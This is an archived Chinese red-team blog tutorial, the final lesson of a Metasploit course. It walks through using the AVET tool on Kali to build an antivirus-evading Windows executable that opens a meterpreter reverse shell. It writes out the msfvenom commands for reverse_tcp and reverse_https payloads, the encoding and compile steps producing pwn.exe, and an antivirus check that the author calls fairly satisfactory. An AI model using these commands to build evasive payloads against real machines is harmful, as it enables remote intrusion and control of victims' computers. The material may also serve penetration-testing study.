---
title: Metasploit系列课程第八课
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/MSF8-0.html
published_at: '2017-07-02'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Metasploit
summary: Metasploit系列课程第八课 最后的最后一课。这次和以往不同，最后一课不打算用视频，想用文章的形式给各位体现，说实在的个人的时间实在不太充裕，也是最近抽空给各位写下这篇文章。。。 Metasploit 系列教程 => 链接:<https://pan.baidu.com/s/1dFzPkJZ>
  密码:evwg
license: 版权归原作者所有
content_hash: sha256:2c377526291f1fada5baea0fe17560f83bef358eb1975b14205e00d20be34d72
---

> **原文标题**：Metasploit系列课程第八课
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/MSF8-0.html>
> **发布日期**：2017-07-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498995788979.jpg)

## 0x00

Metasploit系列课程第八课 最后的最后一课。这次和以往不同，最后一课不打算用视频，想用文章的形式给各位体现，说实在的个人的时间实在不太充裕，也是最近抽空给各位写下这篇文章。。。
&nbsp;
Metasploit 系列教程 => 链接:<https://pan.baidu.com/s/1dFzPkJZ> 密码:evwg
 周年庆版 V1.6 github =><https://github.com/demonsec666/secist_script>

## 0x01

Metasploit系列课程第八课这次使用到的工具呢是(AVET)

1.下载地址 : <https://github.com/govolution/avet> (其中的几篇pdf 文章不错)
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498995978528.jpg)

&nbsp;
2.在kali中使用这款工具呢。作者提示我们需要安装一样编译器是（tdm-gcc）（作者提供我的，不知道为什么装不上，所以我从官网上下载了，各位也可以使用我提供的）
<http://tdm-gcc.tdragon.net/download> 链接:<https://pan.baidu.com/s/1dFzPkJZ> 密码:evwg
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996174820.jpg)

&nbsp;
3.我们下载完后，将开始使用wine 在kali上安装tdm-gcc（在kali中会有中文乱码，可以跟着我图中步骤走，左图为我mac ，右图为kali 使用wine的情况，因时间关系我未去解决编码的问题，先凑合着看）
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997269209.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996586904.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996688455.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996753536.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996825354.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996885631.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498996998833.jpg)

&nbsp;
正在安装

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997015884.jpg)

&nbsp;
安装完毕

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997099344.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997137286.jpg)

&nbsp;
&nbsp;

## 0x02

1. 我们看下大致的目录情况
   &nbsp;

   ![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997475884.jpg)

   &nbsp;

   ![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997487062.jpg)

   &nbsp;
    2.使用方法根据作者提示给我们的是这样的
   &nbsp;

   ![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498997239538.jpg)

   &nbsp;

   ```
   root@kalidan:~/tools/avet# ./build/build_win32_meterpreter_rev_https_20xshikata.sh
   ```

   那么我们可以看到他这边调用的是build的目录下的 build_win32_meterpreter_rev_https_20xshikata.sh,使用shell脚本
   我们大致的看下这个脚本的代码：

   ```

   ```

#build_win64_meterpreter_rev_tcp_xor
环境变量定义
. avet/build/global_win64.sh

# make meterpreter reverse payload

#制作msf reverse payload
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=xxxxx lport=xxx -e x64/xor -f c –platform Windows > avet/sc.txt
#make_avet 格式化 这个 shellcode
./avet/format.sh avet/sc.txt > avet/scclean.txt && rm avet/sc.txt
#调用 make_avet, compile
./avet/make_avet -f avet/scclean.txt -X -E
$win64_compiler -o output/pwn.exe avet.c
输出pwn.exe

# cleanup

rm avet/scclean.txt && echo “” > avet/defs.h

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498998133097.jpg)

&nbsp;
3. 使用制作payload执行的过程

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498998245364.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498998316743.jpg)

&nbsp;
4.其中只要我们修改的代码呢其实就是msfvenom那段代码 将LHOST 和LPORT 改成自己想要的就可以了

```
msfvenom -p windows/meterpreter/reverse_https lhost=192.168.116.128 lport=443 -e x86
```

那么我们重新生成一次，并手动的开启MSF 。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1499000792945.jpg)

&nbsp;
在运行之前我们可以对pwn.exe检测一次是否能绕过AV
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1498999379841.jpg)

&nbsp;
效果还算是理想
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1499000080489.jpg)

&nbsp;
运行 制作成的pwn.exe后 得到meterpreter.

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1499001086561.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1499001129527.jpg)

&nbsp;
那么shell脚本下 可以这么写

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1499002903000.jpg)

&nbsp;
项目已经上传在GitHub项目中了
最后的彩蛋 我使用ruby 做的GUI=> GTK

## 视频演示：
